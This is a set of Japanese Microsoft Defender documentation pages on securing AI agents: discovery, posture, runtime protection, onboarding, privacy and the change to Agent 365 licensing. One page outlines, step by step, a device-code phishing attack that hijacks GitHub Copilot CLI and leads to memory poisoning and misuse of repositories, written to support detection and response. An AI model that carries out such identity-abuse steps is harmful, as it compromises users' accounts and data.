Microsoft Defenderは、信頼されたエージェントワークフローにおけるアイデンティティベースの攻撃パターンの検出により、AIエージェント保護を拡張します。 これらの検出は、身元、認可、リソースシグナルを関連付けることで、信頼されたエージェントが関与する攻撃を調査し阻止するセキュリティチームを支援します。 詳細については、「 [信頼されたID攻撃からAIエージェントを保護する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/protect-ai-agents-from-trusted-identity-attacks)」を参照してください。

開始するには、「Microsoft Defenderを[使用して AI エージェントのセキュリティを有効にする」を](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/get-started-defender-security-for-ai)参照してください。

| 機能 | 説明 | 詳細情報 |
| --- | --- | --- |
| **AI エージェントの検出** | [サポートされているエンドポイント上のローカル AI エージェント](https://learn.microsoft.com/ja-jp/defender-endpoint/discover-local-ai-agents)や、[Microsoft Agent 365 SDK](https://learn.microsoft.com/ja-jp/microsoft-agent-365/developer/) を使用して構築された Microsoft 以外のエージェントを含む、Agent 365 にオンボードされたすべてのエージェントを確認できます。 Microsoft Defenderの高度なハンティングのKusto 照会言語 (KQL) クエリ、または Defender ポータルの [AI 資産] ページを使用して、エージェントの詳細を表示します。 | [Microsoft Defender を使って AI エージェントを検出し、セキュリティ態勢を評価する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-inventory) |
| **エージェントのセキュリティ態勢管理** | Microsoft Defenderで高度な検出を使用します。構成ミス、危険なエージェント設定、過剰なアクセス許可を特定するのに役立つ事前構築済みのクエリを提供します。 | [Microsoft Defender を使って AI エージェントを検出し、セキュリティ態勢を評価する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-inventory) |
| **リアルタイム保護** | リアルタイム保護は、エージェント365エージェントがWork IQ MCPおよびAgent 365にオンボーディングされた顧客MCPツールを使用する場合、ツールの呼び出しや応答をセキュリティポリシーに対して評価します。 デフォルトのルールはアクティビティを監査しますが、カスタムルールはマッチングアクションの実行前にブロックできます。 監査およびブロックされた活動は、ハンティングや自動化のための `BehaviorInfo` テーブルに挙動として記録されます。 | [Microsoft Defender を使って AI エージェントをリアルタイムで保護する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-real-time-protection) |
| **脅威検出、調査、ハンティング** | ほぼリアルタイムの検出は、間接プロンプト注入、回避技術、悪意あるコンテンツ伝播、秘密リーク、大規模言語モデル(LLM)偵察、疑わしいIPアクセスなどの脅威についてAgent 365の観測可能性データを分析します。 Microsoft Defenderはアラートをインシデントと関連付け、高度なハンティングはアナリストがエージェントの活動を他のセキュリティデータと照会できるようにします。 | [Microsoft Defenderを使用してAIエージェントへの脅威を検出・調査する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-detection-protection) |
| **信頼されたエージェントワークフローにおけるアイデンティティ侵害の検出** | 通信、アイデンティティ、認可、リソースシグナルを関連付けることで、信頼されたエージェントワークフローにおけるアイデンティティベースの攻撃パターンを検出し、高信頼度のSOC調査と中断を支援します。 | [AIエージェントを信頼されたIDを悪用した攻撃から保護する](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/protect-ai-agents-from-trusted-identity-attacks) |

### Microsoft Entra エージェント IDとの統合

Note

検出されたローカルエージェント向けの Microsoft Entra エージェント ID との統合はプレビュー段階です。

[Microsoft Entra エージェント ID](https://learn.microsoft.com/ja-jp/entra/agent-id/what-is-microsoft-entra-agent-id)はAIエージェントにアイデンティティを提供します。 Defenderは発見されたエージェントをこのIDに関連付けます。 この関連付けにより、エージェントはリスクとガバナンスの共通の枠組みに組み込まれます。

検出されたエージェントに関する追加の Windows、ウイルス対策、およびライセンス要件については、「[検出されたエージェントのための Microsoft Entra エージェント ID(プレビュー)](https://learn.microsoft.com/ja-jp/defender-endpoint/discover-local-ai-agents#microsoft-entra-agent-id-for-discovered-agents-preview)」を参照してください。

#### エージェントの発見とアイデンティティ

Defender がサポートされているローカル エージェントを検出すると、そのエージェントの ID 情報を Microsoft Entra エージェント ID に作成します。 このIDはエージェントをユーザーおよびデバイスとリンクさせます。 これにより、Defender と Entra がエージェントを共通で呼べるようになっています。

エージェントIDタグ付けは、エージェントのアクティビティをそのアイデンティティに紐付けます。 エージェントはタグ付けなしでディスカバリーをサポートできます。 例えば、Defender はサポートされている VS Code 拡張機能を検出しますが、それらの拡張機能はエージェント ID タグ付けをサポートしていません。

詳細については、「[ローカルAIエージェントの発見](https://learn.microsoft.com/ja-jp/defender-endpoint/local-agent-discovery-overview)」および「[AIエージェントサポートマトリックス](https://learn.microsoft.com/ja-jp/defender-endpoint/ai-agent-support-matrix#ai-agent-discovery-support)」を参照してください。

#### エージェントリスクとガバナンス

共有されたアイデンティティは、エージェントをリスクおよびガバナンスツールとつなげます。 Defenderはエージェント設定、デバイスおよびユーザーのコンテキスト、アクティブなアラートを用いてリスクを評価します。 この文脈を活用してリスクをレビューし、エージェントが必要とするコントロールを決定してください。 詳細については、「[Microsoft Defender における AI エージェントの姿勢リスク](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-assessment)」を参照してください。

Defenderのランタイムシグナルは[動的エージェントのリスク](https://learn.microsoft.com/ja-jp/entra/id-protection/concept-risky-agents)評価に役立ちます。 これには悪意のあるプロンプトやリスクの高い行動の検出が含まれます。 これは Windows でサポートされているローカルエージェントに適用されます。 Microsoft Entra 条件付きアクセス はこのリスクを評価できます。 その後、ポリシーは高リスクの補助エージェントを通じたアクセスをブロックすることができます。

これらのポリシーはエージェントユーザーアカウントではなく人間のユーザーを対象としています。 既存のユーザーポリシーは引き続き適用されます。

セットアップ手順については、「 [条件付きアクセスでアシシティブエージェントを安全にする(プレビュー)](https://learn.microsoft.com/ja-jp/entra/identity/conditional-access/policy-assistive-agents)」を参照してください。

#### カバレッジおよびアクセス制御

アイデンティティだけではタグ付けが有効になったりポリシーを強制したりするわけではありません。 アシスティブ エージェント ポリシーには、サポートされているサインイン フローが必要です。 フローはエージェントのアイデンティティを Entra に渡さなければなりません。 すべてのエージェントや依頼がこの要件を満たすわけではありません。

既存のユーザーアクセスポリシーを維持します。 新しいポリシーを適用する前に、レポート専用モードでテストしてください。 新しいトークンリクエストをブロックしても、既存のトークンやセッションが一度に終了する保証はありません。

また、ディスカバリー、ポスチャーリスク、アクセス制御に関するライセンス要件も異なります。 [ディスカバリーライセンス](https://learn.microsoft.com/ja-jp/defender-endpoint/discover-local-ai-agents#licensing)と[ポリシーの前提条件](https://learn.microsoft.com/ja-jp/entra/identity/conditional-access/policy-assistive-agents#prerequisites)を参照してください。

### Microsoft Defenderを使用して AI インフラストラクチャを保護する

AI アプリケーションとエージェントが依存するジェネレーティブ AI モデル、サービス、インフラストラクチャを保護することが重要です。 侵害されたモデル、安全でない構成、または公開されている依存関係により、複数の AI ワークロードに影響を与えるサプライ チェーン リスクが発生する可能性があります。

AI インフラストラクチャの脅威保護を有効にする方法については、「AI [サービスの脅威保護を有効にする](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/ai-onboarding)」を参照してください。

次の表に、生成型 AI モデルとアプリケーションのセキュリティ保護に役立つMicrosoft Defender機能を示します。

| 機能 | 説明 | 詳細情報 |
| --- | --- | --- |
| **AI インフラストラクチャの検出** | デプロイされたモデル、サービス、関連する AI リソースなど、organizationの AI インフラストラクチャの統合ビュー。 | [AIセキュリティ態勢管理](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/ai-security-posture) |
| **AIインフラセキュリティ態勢管理** | モデル、依存関係、コード リポジトリ、コンテナー イメージなど、AI 成果物全体の脆弱性と構成の誤りを特定します。  組み込みのセキュリティに関する推奨事項と攻撃パス分析を使用して、修復に優先順位を付けます。  マルウェア、安全でないオペレーター、シリアル化の脆弱性、AI ライフサイクル全体を通じて公開されているシークレットなどのセキュリティ リスクについて、AI モデルを継続的に評価します。 | [AIセキュリティ態勢管理](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/ai-security-posture) |
| **脅威検出** | Microsoft Foundry を使用して構築された生成型 AI アプリケーションを対象とする脅威 (疑わしいプロンプト アクティビティや異常な実行動作など) を検出し、コンテキスト信号がセキュリティ アラートに表示されます。 | [AIサービス向けアラート](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/alerts-ai-workloads) |
| **脅威調査とハンティング** | Microsoft Defender のインシデント相関分析と Advanced Hunting 機能は、AI インフラストラクチャの脅威の全体像と影響範囲を把握するのに役立ちます。 | [Microsoft Defender ポータルでのインシデントとアラートを調査する](https://learn.microsoft.com/ja-jp/defender-xdr/incidents-overview) |
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/get-started-defender-security-for-ai"} -->
## Microsoft Defenderを使用して AI エージェントのセキュリティを有効にする - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/get-started-defender-security-for-ai
- Summary: データ ソースの構成、Microsoft 365の接続、Copilot Studioのオンボードを行うことで、AI エージェントのMicrosoft Defenderセキュリティを有効にします。

Microsoft Defender [Microsoft Agent 365](https://learn.microsoft.com/ja-jp/microsoft-agent-365/overview) と統合して、組織内の AI エージェントをセキュリティで保護します。 エージェント 365 にオンボードしたら、AI エージェントがテナント内のエージェントを対象とする脅威を検出、保護、対応するためのセキュリティを有効にします。 エージェントのセキュリティ機能の概要については、[Microsoft Defenderを使用した AI エージェントの保護](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/defender-security-for-ai#protect-ai-agents-using-microsoft-defender)に関するページを参照してください。

オンボーディングには、データ収集の有効化、Microsoft 365 アプリ コネクタの接続、およびリアルタイム保護のための Copilot Studio のオンボーディングが含まれます。

### 前提条件

ローカル エージェントは、クラウド エージェントとは別にオンボードされます。 ローカルAIエージェントを検出するには、[検出の前提条件](https://learn.microsoft.com/ja-jp/defender-endpoint/discover-local-ai-agents#prerequisites)を満たしてください。 Discovery では、AI エージェントランタイム保護を有効にする必要はありません。 ランタイム保護を別途設定するには、「 [AI エージェントランタイム保護の設定](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-ai-agent-runtime-protection)」をご覧ください。

クラウドエージェントをオンボーディングする前に、以下を用意していることを確認してください:

- [Microsoft Agent 365 にオンボードする。](https://learn.microsoft.com/ja-jp/microsoft-agent-365/overview)
- Microsoft Entra IDのセキュリティ管理者ロール以上。

### データ ソースの接続

テナント内の AI エージェントを表示、調査、保護するために使用Microsoft Defenderデータ ソースを構成するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[設定]**&gt;[**SECURITY for AI]\(AI のセキュリティ**\)&gt;**Get started** に移動します。

    エージェント 365 にオンボードすると、AI エージェントの検出、セキュリティ体制評価、脅威検出など、AI エージェントのセキュリティが自動的に有効になります。 **[有効化]** トグルは既定でオンになっています。 AI エージェントのデータ収集を停止するには、[ **オフ**] に切り替えます。

    セットアップ チェックリストには、必要なデータ ソースとオプションのデータ ソースの状態が表示されます。 **Agent 365は** AIエージェントの統一的な可視性を提供し、自動的に **完了** としてマークされます。
3. Microsoft 365 コネクタを有効にして、AI エージェント アクティビティの[調査と高度なハンティング機能](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-detection-protection)を取得します。

    1. [**作業の開始**] ページで、**Microsoft 365 コネクタ**ステップを選択します。
    2. [**Microsoft 365 コンポーネントの選択**] ステップで、AI エージェントの監視に必要な少なくとも 2 つのコンポーネントを選択します。

        - **Microsoft Entra ID 管理イベント**: Microsoft Entra ID で実行された管理者アクティビティを監査します。
        - **Microsoft 365 アクティビティ**: Microsoft 365 アプリ内でユーザーが実行したアクティビティを監査します。

        **Microsoft Entra ユーザーおよびグループ**はすべての監視機能の前提条件であり、デフォルトで選択されています。
    3. [**Microsoft 365接続**] を選択して、コネクタのセットアップを完了します。

    コネクタがアクティブな場合、その状態は **[接続済み**] と表示されます。

    Note

    Copilot Studio エージェントの場合、Microsoft 365 コネクタが接続されていない場合、これらの操作に関連するアラートやインシデントは Microsoft Defender ポータルに表示されません。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/privacy-defender-agent-365"} -->
## Agent 365の一部としてのMicrosoft Defenderでのデータ処理とプライバシー - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/privacy-defender-agent-365
- Summary: Microsoft Defenderが顧客データを処理し、Microsoft Agent 365の一部として提供されたときにプライバシー要件をサポートする方法について説明します。

[Microsoft Agent 365](https://www.microsoft.com/microsoft-agent-365)の一環として、Microsoft Defenderでは、エージェントの検出、姿勢評価、脅威検出、リアルタイム保護など、AI エージェントのセキュリティ機能が提供されます。 これらの機能は、Microsoft Defender ポータルの **Security for AI** エクスペリエンスの一部であり、セキュリティ チームに AI エージェントとインフラストラクチャを可視化し、迅速な攻撃、安全でないツールの使用、資格情報の公開、データ流出などのリスクに対する検出、調査、対応をサポートします。 詳細については、「[Microsoft Defenderを使用して AI エージェントを保護](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/defender-security-for-ai#protect-ai-agents-using-microsoft-defender)する」を参照してください。

この記事では、Microsoft Defenderがこれらの AI エージェントセキュリティ機能のデータを収集、格納、および使用する方法について説明します。 すべてのAgent 365 サービスに適用されるコミットメントについては、「[データ処理、データ所在地、およびコンプライアンスに関するAgent 365監視」](https://learn.microsoft.com/ja-jp/microsoft-agent-365/admin/data-residency-protection-compliance)を参照してください。

### 収集されるデータ

AI エージェントのセキュリティ機能の一部として、Microsoft Defenderは次を収集します。

- 実行中にエージェントによって送信された**監視可能なトレース ペイロード**。 ペイロードには、開発者がエージェントをインストルメント化する方法に応じて、セッションの入力と出力が含まれる場合があります。 顧客と開発者は、エージェントインストルメンテーションを構成することで、トレース ペイロードに含まれるものを制御します。
- **エージェント構成属性**は、Agent 365 レジストリから取得され、デバイス上のローカル エージェントについては Microsoft Defender for Endpoint から取得されます。 例: エージェント名、種類、バージョン、構成済みツール、接続モデル、公開された場所。
- エージェント セッションに関連付けられているユーザー **ID** (Microsoft Entraユーザー ID など)。
- 識別可能な情報を直接公開することなく、分析と傾向検出に使用されるユーザー データから派生**した仮名化された識別子**。
- **テナント、サブスクリプション、およびエージェントの識別子**。監視データを適切な組織に分割し、ルーティングし、関連付けるために使用されます。

管理者は、他のAgent 365 サービスに影響を与えることなく、[Defender 設定ページ](https://security.microsoft.com)からこれらの機能を個別に有効または無効にすることができます。 お客様は、エージェントのインストルメンテーションと Defender 構成設定を通じて収集されたデータも制御します。

### データの保存場所

Agent 365の一環として、Microsoft Defenderは次のAzureリージョンで動作します。

| テナントプロビジョニングの場所 | データの保存場所 |
| --- | --- |
| 欧州連合または英国 | 欧州連合 |
| その他のすべてのリージョン | 米国 |

作成後、テナントを別の場所に移動することはできません。

### データ保持

Agent 365の一部として、Microsoft Defenderは次を保持します。

- 追跡ペイロード、入力と出力、ユーザー識別子などの**監視可能性とセッション データ**は、最大 30 日間です。 この間、データはMicrosoft Defender ポータルで使用できます。
- **エージェント インベントリ データと[、](https://learn.microsoft.com/ja-jp/defender-xdr/data-privacy)最大 180 日間Microsoft Defenderと共有されるデータ**。

Microsoft Defenderは、契約終了または期限切れから 30 日以内にこの顧客データを削除します。

### データの使用

Microsoft は、Microsoft [のプライバシーに](https://privacy.microsoft.com/privacystatement)関する声明のプライバシーに関するコミットメントに従って、複数のテナントで見られるパターンと脅威インテリジェンスを使用して、防止と検出の機能を向上させます。

Microsoft では、ユーザーの同意なしに顧客データを使用して AI モデルをトレーニングすることはありません。 [Microsoft 製品条項](https://www.microsoft.com/licensing/terms/)に従って、Microsoft は、顧客の文書化された指示に従わない限り、顧客データを使用して生成型 AI 基盤モデルをトレーニングしません。

### Microsoft 内でのデータ共有

Agent 365の一環として、Microsoft Defenderは顧客データを含むデータを、お客様がライセンスを取得した他の Microsoft 製品と共有します。 次のものが含まれる場合があります。

- Microsoft Defender
- Microsoft Defender for Endpoint（エンドポイント用マイクロソフトディフェンダー）
- Microsoft セキュリティ露出管理
- Microsoft Entra ID 保護

Government Community Cloud (GCC) のお客様の場合、サービス オファリングの場所によっては、政府機関と商用クラウド環境の間でデータ共有が行われる場合があります。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/protect-ai-agents-from-trusted-identity-attacks"} -->
## 信頼されたIDを悪用する攻撃から AI エージェントを保護する (プレビュー) - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/protect-ai-agents-from-trusted-identity-attacks
- Summary: Microsoft Defender が、信頼されたエージェントのワークフローを武器化して、個人情報侵害を下流のリソース悪用へと変えるデバイスコードのフィッシング攻撃をどのように検知し阻止するかを学びましょう。

Important

現在、この機能はパブリック プレビュー段階にあります。 Microsoft Defender プレビューの用語は、パブリック プレビュー段階の機能に適用されます。

Microsoft Defender は、セキュリティチームが攻撃者が信頼されたエージェントのワークフローを武器化するために利用する ID 侵害パターンを検出し、阻止するのを支援します。 この記事では、GitHub Copilot CLI を標的としたデバイスコードフィッシングのシナリオと、Microsoft Defender での調査および妨害方法について説明します。

### Overview

AI エージェントは、攻撃者が ID 侵害を自律的な行動へと変える新たな方法を導入します。

ID が漏洩すると、信頼できるエージェントが正当な権限を用いて悪意のある行為を行う可能性があります。 ID とは、エージェントが武器化される攻撃経路です。 これらの攻撃を調査し阻止するためには、防御者は攻撃者がどこに侵入したか、どのエージェントが関与していたか、エージェントがどのアイデンティティで運用していたか、どのアイデンティティや資格情報を行使したか、そしてどの下流リソースが影響を受けたかをエンドツーエンドで把握する必要があります。 私たちの目標は、攻撃者が信頼されたエージェントを悪用して ID の侵害を後続リソースの不正利用に変えることから、お客様を守ることです。

Microsoft Defenderは、この攻撃チェーンの最も早い段階かつ実行可能なエントリーポイント、すなわちエージェントを呼び出すアイデンティティの侵害に焦点を当てることで、この目的に対応しています。

この記事では、GitHub Copilot CLI に対するデバイスコードフィッシングのシナリオに焦点を当て、Defender がこの身元侵害パターンを下流リソース悪用に拡大する前に検出し阻止する方法を示します。

### 前提条件

これらの検出および応答ワークフローを有効にするには、以下の前提条件がすべて満たされていることを確認してください。

- Microsoft 365 E5 ライセンスを持ち、Microsoft Defender for Office 365 にオンボーディングされており、Microsoft Defender for Cloud Apps コネクターが Microsoft 365 に接続されています。 セットアップのガイダンスについては、「[Microsoft Defender for Cloud Apps における Microsoft 365 の保護](https://learn.microsoft.com/ja-jp/defender-cloud-apps/protect-office-365)」を参照してください。
- **ユーザーのクリックを追跡** が有効になっている場合、該当するユーザーおよびワークロード (メールおよび Microsoft Teams) ではセーフ リンク保護が有効になっています。 設定ガイダンスについては、「[Microsoft Defender for Office 365 におけるセーフリンクポリシーの設定](https://learn.microsoft.com/ja-jp/defender-office-365/safe-links-policies-configure)」を参照してください。
- Microsoft Defender for Cloud Apps の GitHub コネクタがエンタープライズ レベルで接続されています。 セットアップのガイダンスについては、「[GitHub Enterprise 環境の保護](https://learn.microsoft.com/ja-jp/defender-cloud-apps/protect-github)」を参照してください。
- Microsoft Defender は、**GitHub Enterprise Managed Users (EMU) を使用している GitHub Enterprise** の場合にのみ、このシナリオを検出できます。これは、この検出に必要なテレメトリが現在 EMU ユーザーに対してのみ利用可能であるためです。
- Disruptionは現時点では、Microsoft Entra ID とフェデレーションしている GitHub Enterprise Managed Users（EMU）でのみ機能します。

### 攻撃シナリオ:GitHub Copilot CLI に対するデバイスコードフィッシング

このシナリオは、攻撃者が信頼された認可フローを悪用し、AI支援ワークフローで侵害されたアイデンティティパスを武器化する方法を示しています。

#### 攻撃の仕組み

[Image: デバイスコードのフィッシングフローの図で、リクエストコード、送信ルアー、ユーザー承認、攻撃者に発行されたトークン、および OAuth 権限を付与した攻撃者のアクションを表示します。]

ユーザーは、攻撃者が管理するクライアントによって開始された正当な GitHub デバイスコード要求を承認します。 概念図。

1. **開始:**攻撃者は Copilot CLI デバイスコードサインイン要求を開始します。
2. **誘惑:**攻撃者は、ITリクエストやCopilotライセンスチェックを口実に、ショートコードとGitHub認証リンクをユーザーに送ります。 認証ページは実際にGitHubがホストしており、正規ドメインだけでは誰がリクエストを始めたのかは特定できません。
3. **承認:**ユーザーは GitHub ページを開き、必要に応じてサインインしてリクエストを承認します。 これがソーシャルエンジニアリングのステップです。
4. **サインイン:** 承認後、攻撃者制御のクライアントは自動的にサインインを完了します。
5. **操作:** 攻撃者は、アプリケーションに付与された権限および影響を受けたアカウントに利用可能なリソースの範囲内で行動できます。

#### Impact

この攻撃が成功した場合、**メモリポイズニング**、**過去のやり取りでクラウドに同期されたセッション**の悪用、無許可リポジトリ**へのアクセス**、侵害された信頼されたエージェントワークフローを通じて行われる悪意ある行為が可能になります。 活動は正当なアイデンティティと承認されたフローから来ているように見えるため、侵害が早期に発見され阻止されない限り、影響は急速に広がり得ます。

### 検出

Microsoft Defender は現在、このシナリオに対して以下の検出を提供します:

| アラート のタイトル | MITRE ATT&CK の手法 | Severity |
| --- | --- | --- |
| **メールによるGitHub Copilot CLIデバイスコードのフィッシングが疑われる** | **初期アクセス(T1566.002)、認証情報アクセス(T1528)** | 高 |
| **Microsoft Teams を介した GitHub Copilot CLI デバイスコードのフィッシングが疑われる** | **初期アクセス(T1566.002)、認証情報アクセス(T1528)** | 高 |

#### アラートの説明

ユーザーがフィッシングされてGitHubデバイス認証を完了させられた可能性があります。 Defenderは、GitHub Copilot CLIデバイスコードフィッシングに関連するOAuthトークン活動を観察しました。 影響を受けるアカウントはGitHub EMUアカウントである可能性があります。

#### アラートが真陽性か偽陽性かを判断する

- **真の陽性:**ユーザーが意図的に GitHub Copilot CLI デバイス認証リクエストを開始していないことを確認できた場合、または関連する GitHub OAuth アクティビティが不審または未承認である場合。

    **推奨される対応:** 自動中断アクションを確認してください。 障害が発生しなかった、または失敗した場合は、影響を受ける GitHub EMU アカウントを手動で一時停止または無効化してください。
- **誤検知:** 調査の結果、ユーザーが意図的にリクエストを開始し、その活動が予想されるビジネス利用と一致していることを確認できます。

    **推奨されるアクション:** アラートを無視します。

#### 侵害の範囲を理解する

- アラート時間ウィンドウで関連する GitHub OAuth 認可/トークンアクティビティを確認します。
- 影響を受ける可能性のあるGitHub EMUアカウントに関連するすべてのIDとセッションを確認してください。
- 同じルアーインジケーターが追加のユーザーに対して使用されたかどうかを確認しましょう。

### Microsoft Defender における SOC エクスペリエンス

以下のビューは、SOCがインシデントグラフを用いてこの問題をどのようにさらに調査できるかを示しています。 アラートを開き、何が起きたかと推奨される対応を確認します。

[Image: GitHub Copilot CLIデバイスコードフィッシングに関するSOC調査体験のスクリーンショット。]

### 混乱

このシナリオでは、Microsoft Defender XDR は、影響を受ける GitHub Enterprise Managed User (EMU) を無効にすることでアラートが発生した際に自動的に中断アクションを実行します。 この操作は、組織のアイデンティティ プロバイダーを通じて影響を受けたマネージド ID を一時停止し、攻撃者のアクセスを中断します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/transition-agent-security-to-agent-365"} -->
## Microsoft Copilot Studioと Microsoft Foundry エージェントのセキュリティ機能をMicrosoft Agent 365に移行する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/transition-agent-security-to-agent-365
- Summary: 2026 年 7 月 1 日にクラウドのMicrosoft Agent 365 ライセンスに移行するために、Microsoft Defender for Cloud AppsとMicrosoft Defenderで AI エージェントのセキュリティ機能として実行するアクションについて説明します。

2026 年 7 月 1 日より、Microsoft Copilot Studio および Microsoft Foundry エージェントの AI エージェントセキュリティ機能には、Microsoft Agent 365 ライセンスが必要です。 これらの機能は、既存のDefender for Cloud Appsまたは Defender for Cloud ライセンスの対象ではなくなりました。 Agent 365資格のあるライセンスを持たないテナントは、2026 年 7 月 1 日にこれらの機能にアクセスできなくなります。

Agent 365にオンボードすると、これらのエクスペリエンスはMicrosoft Defender ポータルに残ります。これは、Agent 365監視ログとエージェント レジストリを使用して、エージェント インベントリ、リアルタイム脅威保護、環境全体の一貫した姿勢の単一の信頼できるソースとして提供されます。

次のセクションでは、エージェント 365 ライセンスを必要とする機能の一覧を示し、移行後のエクスペリエンスの変化について説明し、2026 年 7 月 1 日より前に環境を準備するための詳細なアクションを提供します。

### 2026 年 7 月 1 日現在、Microsoft Agent 365 ライセンスが必要な機能

現在、Microsoft Defender for Cloud AppsとクラウドのMicrosoft Defenderを通じて、これらの機能は、2026 年 7 月 1 日以降、Agent 365対象ライセンスのないテナントでは完全に無効になります。

- **Microsoft Copilot Studio エージェント** — 以前はMicrosoft Defender for Cloud Appsでサポートされています。

    - エージェントの検出と姿勢
    - エージェントの脅威検出とリアルタイム保護
    - Agent 365監視ログを利用した Advanced Hunting でのエージェント アクティビティの調査
- **Microsoft Foundry エージェント** - 以前は、Microsoft Defender for Cloud でサポートされています。

    - マルチクラウドを含むクラウドでホストされるエージェントの検出とセキュリティ体制 (以前は Defender Cloud Security Posture Management プランで利用可能)
    - エージェントの脅威保護 (以前は AI サービス用 Defender プランで利用可能)

    注:

    Defender Cloud Security Posture Management (CSPM) は引き続き Microsoft Foundry アカウントとプロジェクトを検出しますが、エージェント レベルの検出、態勢、脅威の検出にはAgent 365 ライセンスが必要です。

### Microsoft Agent 365に移行すると、エクスペリエンスはどのように変わりますか?

##### 高度なハンティング

Advanced Hunting の AI エージェント インベントリは、`AIAgentsInfo` テーブルから新しい`AgentsInfo` テーブルに移行し、AI エージェント インベントリの単一の信頼できるソースとしてMicrosoft Agent 365を利用しています。 `AIAgentsInfo` テーブルは非推奨になります。 `AgentsInfo` スキーマは Microsoft Learn で発行され、Microsoft が発行したコミュニティ クエリは新しいテーブルを使用するように更新されます。

##### 脅威検出アラート

- **Copilot Studio エージェント**: Defender for Cloud Appsの既存の脅威検出アラートは非推奨になります。 同等のアラートは、2026 年 7 月 1 日以降Microsoft Agent 365監視ログに対して実行され、ライセンスが付与されたテナントの Defender ポータルを通じて引き続き使用できます。
- **Foundry エージェント**: AI サービス用 Defender プラン内の既存のエージェント固有のアラートは非推奨になります。 同等のアラートは、Agent 365監視ログに対して実行されます。 AI サービス用 Defender プランでは、Azure OpenAI などの Foundry モデルが引き続きサポートされます。

##### リアルタイム保護

- **Agent 365リアルタイム保護**: 従来のリアルタイム保護規則 (監査モードとブロック モードの両方) によって生成されたアラートは、同等の高度なハンティング[動作](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-behaviorinfo-table)に置き換えられます。 動作では、これらのイベントがクエリ可能なテレメトリとして `BehaviorInfo` テーブルに記録されるため、カスタム検出、ハンティング クエリ、ダウンストリーム自動化を構築できます。 ほぼリアルタイムの検出アラートは変更されません。
- **Copilot Studio (Defender for Cloud Apps経由):** Defender for Cloud Appsを介したMicrosoft Copilot Studioのリアルタイム保護は、このエクスペリエンスを引き続き使用するテナントに対して変更されません。 何もする必要はありません。

重要

現在、既存のAgent 365ルールで**ブロック**するように構成されているテナントは、2026 年 7 月 1 日にブロックを停止します。 ブロックを再開するには、2026 年 7 月 1 日以降、&gt;&gt;&gt;で使用できる新しいリアルタイム保護ポリシー エクスペリエンスでルールを定義します。

##### サード パーティのクラウド エージェント (以前は Defender for Cloud を使用)

サード パーティのクラウド エージェントは、Microsoft Defender for Cloud コネクタを使用して検出できなくなります。 サード パーティのクラウド エージェントの検出を続行するには、「 [Microsoft 365 エージェント レジストリでのレジストリ同期 (プレビュー)」](https://learn.microsoft.com/ja-jp/microsoft-agent-365/admin/agent-registry)を参照してください。

##### Microsoft Defender ポータルの変更

Microsoft Agent 365対象ライセンスを持つテナントの場合、Microsoft Defender ポータルでは次のエクスペリエンスを引き続き使用できます。

- AI エージェントのインベントリと資産ページ
- AI エージェントの推奨事項 (Foundry エージェント)
- `AIAgentsInfo` 高度なハンティングのテーブル ( `AgentsInfo` に移行されるまで)
- [AI 設定のセキュリティ] ページ

[**クラウド資産**] の [**AI エージェント**] サブタブは、すべての顧客に対して削除されます。

対象となるライセンスを持たないテナントの場合、これらのエクスペリエンスは、必要なライセンスに関するガイダンスに置き換えられます。

##### Azure portal の変更 (Foundry エージェント)

Microsoft Foundry エージェント データは、次のAzure portalエクスペリエンスに表示されなくなります。

- データと AI ダッシュボード
- クラウド セキュリティ エクスプローラー

### 準備に必要な事柄

注:

一部の手順 (ポリシーの再定義など) は、2026 年 7 月 1 日以降に利用できます。

1. **テナントにAgent 365適格なライセンスがあることを確認**する - 現在のライセンスを、[Microsoft Agent 365概要](https://learn.microsoft.com/ja-jp/microsoft-agent-365/overview)に記載されている適格性と前提条件に照らして確認します。 対象となるライセンスを持たないテナントは、2026 年 7 月 1 日のカットオーバー時にエージェントのセキュリティ機能を失います。
2. **まだライセンスを取得していない場合は、Agent 365試用版を開始**します。Agent 365管理者主導の試用版は 30 日間 25 シートで利用できます。 Microsoft 管理 センターには、残りの試用日を含むバナーが表示されます。 課金アクセス許可を持つ管理者は、試用版の詳細を表示し、バナーから直接ライセンスを購入できます。 エンタープライズのお客様の場合は、Microsoft アカウント チームにお問い合わせください。
3. **Defender の有効化設定を確認する** - 2026 年 7 月 1 日、すべての AI 用セキュリティ機能は、Defender 設定の単一の **[セキュリティ for AI エージェント** ] トグルの下に統合されます。 トグルが **[オン]** になっていることを確認し、統合された構成を確認します。 トグルがオフの場合、すべてのセキュリティ for AI 機能が無効になります。
4. **高度なハンティング クエリの更新** - `AIAgentsInfo` テーブルを参照している保存済みクエリ、カスタム検出、ワークブックを確認し、2026 年 7 月 1 日までに新しい `AgentsInfo` テーブルを参照するように更新してください。
